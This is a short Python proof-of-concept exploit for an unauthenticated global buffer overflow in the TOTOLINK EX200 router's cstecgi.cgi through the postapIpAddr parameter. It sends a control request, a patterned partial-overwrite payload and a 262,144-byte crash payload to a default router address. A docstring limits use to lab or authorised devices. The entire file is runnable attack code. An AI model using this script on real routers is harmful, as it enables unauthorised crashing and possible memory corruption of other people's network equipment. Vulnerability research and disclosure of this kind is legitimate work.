#!/usr/bin/env python3
"""TOTOLINK EX200 V5.2.3c.7200 - unauthenticated global overflow via cstecgi.cgi
postapIpAddr.  Control, partial overwrite and crash runs.  Only use against a lab
instance or a device you own / are authorized to test.
"""
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"


def post(value, label):
    body = urllib.parse.urlencode({"topicurl": "setApCfg", "postapIpAddr": value}).encode()
    req = urllib.request.Request(BASE + "/cstecgi.cgi", body,
                                 {"Content-Type": "application/x-www-form-urlencoded"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            print(label, r.status, r.read(80))
    except Exception as e:                       # crash / connection reset
        print(label, "exception:", type(e).__name__)


if __name__ == "__main__":
    post("127.0.0.3", "control   ")
    post("A" * 40 + "M" * 40 + "U" * 8, "partial   ")
    post("Z" * 262144, "crash     ")
